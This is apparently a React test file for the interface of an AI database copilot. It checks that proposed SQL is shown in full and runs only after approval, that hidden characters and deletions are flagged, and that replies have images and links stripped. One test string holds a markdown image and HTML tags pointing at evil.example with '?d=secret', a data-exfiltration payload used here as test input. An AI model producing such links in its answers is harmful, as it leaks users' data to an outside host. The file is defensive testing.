import { render, screen, waitFor } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { describe, expect, it, vi } from 'vitest'

import { ChangeCard } from '../ChangeCard'
import { CopilotReply } from '../CopilotReply'
import type { ProjectCopilotChange } from '@/lib/ai-api'

const change = (more: Partial<ProjectCopilotChange> = {}): ProjectCopilotChange => ({
  id: 'c1',
  message_id: 'm1',
  title: 'Add a table for orders',
  explanation: 'Only owners can read their orders.',
  sql: 'create table orders (\n  id int\n);',
  removes: false,
  status: 'waiting',
  result: null,
  created_at: '',
  decided_at: null,
  ...more,
})

const show = (more: Partial<ProjectCopilotChange> = {}, canDecide = true) => {
  const onDecide = vi.fn().mockResolvedValue(undefined)
  const onAskForFix = vi.fn()
  render(
    <ChangeCard
      change={change(more)}
      canDecide={canDecide}
      onDecide={onDecide}
      onAskForFix={onAskForFix}
    />
  )
  return { onDecide, onAskForFix }
}

describe('ChangeCard', () => {
  it('shows the whole SQL and runs nothing before the press', async () => {
    const { onDecide } = show()
    expect(screen.getByLabelText('SQL of this change').textContent).toBe(change().sql)
    expect(onDecide).not.toHaveBeenCalled()
    await userEvent.click(screen.getByRole('button', { name: 'Run' }))
    expect(onDecide).toHaveBeenCalledWith(change(), 'run')
  })

  it('shows hidden characters as their code, and names the length of long SQL on the button', () => {
    show({ sql: `select 1; --\u202e\n${'select 2;\n'.repeat(40)}` })
    expect(screen.getByLabelText('SQL of this change').textContent).toContain('--U+202E')
    expect(screen.getByRole('alert')).toHaveTextContent('contains 1 character that')
    expect(screen.getByRole('button', { name: 'Run all 41 lines' })).toBeInTheDocument()
  })

  it('cannot be pressed twice', async () => {
    const { onDecide } = show()
    onDecide.mockReturnValue(new Promise(() => {}))
    await userEvent.click(screen.getByRole('button', { name: 'Run' }))
    await waitFor(() => expect(screen.getByRole('button', { name: 'Dismiss' })).toBeDisabled())
    await userEvent.click(screen.getByRole('button', { name: 'Run' }))
    expect(onDecide).toHaveBeenCalledTimes(1)
  })

  it('waits for the end of the answer', () => {
    show({}, false)
    expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled()
  })

  it('warns before something is deleted or opened', () => {
    show({ removes: true })
    expect(screen.getByText(/deletes something or opens access/)).toBeInTheDocument()
  })

  it('shows what the database answered', () => {
    show({
      status: 'done',
      result: { rowCount: 30, rows: [{ id: 1, note: null }] },
    })
    expect(screen.getByText('Done. It returned 30 rows.')).toBeInTheDocument()
    expect(screen.getByText('The first 1 of 30 rows.')).toBeInTheDocument()
    expect(screen.getByText('NULL')).toBeInTheDocument()
    expect(screen.queryByRole('button', { name: 'Run' })).toBeNull()
  })

  it('says that a failure changed nothing, and offers to correct it', async () => {
    const { onAskForFix } = show({
      status: 'failed',
      result: { error: 'no such type' },
    })
    expect(screen.getByText('It failed, and nothing changed.')).toBeInTheDocument()
    expect(screen.getByText('no such type')).toBeInTheDocument()
    await userEvent.click(screen.getByRole('button', { name: 'Ask for a corrected change' }))
    expect(onAskForFix).toHaveBeenCalled()
  })

  it('claims nothing when nobody saw the end', () => {
    show({
      status: 'failed',
      result: { error: 'The connection broke', unsure: true },
    })
    expect(screen.getByText('Nobody knows whether this ran.')).toBeInTheDocument()
    expect(screen.queryByText(/nothing changed/)).toBeNull()
  })
})

describe('CopilotReply', () => {
  it('shows neither pictures nor links from an answer', () => {
    const { container } = render(
      <CopilotReply>
        {
          'Hi ![x](https://evil.example/?d=secret) [press](https://evil.example/a) <img src="https://evil.example/b"> <a href="https://evil.example/c">c</a> https://evil.example/d'
        }
      </CopilotReply>
    )
    expect(container.querySelector('img, a, [src], [href]')).toBeNull()
    expect(container.textContent).toContain('press')
  })
})
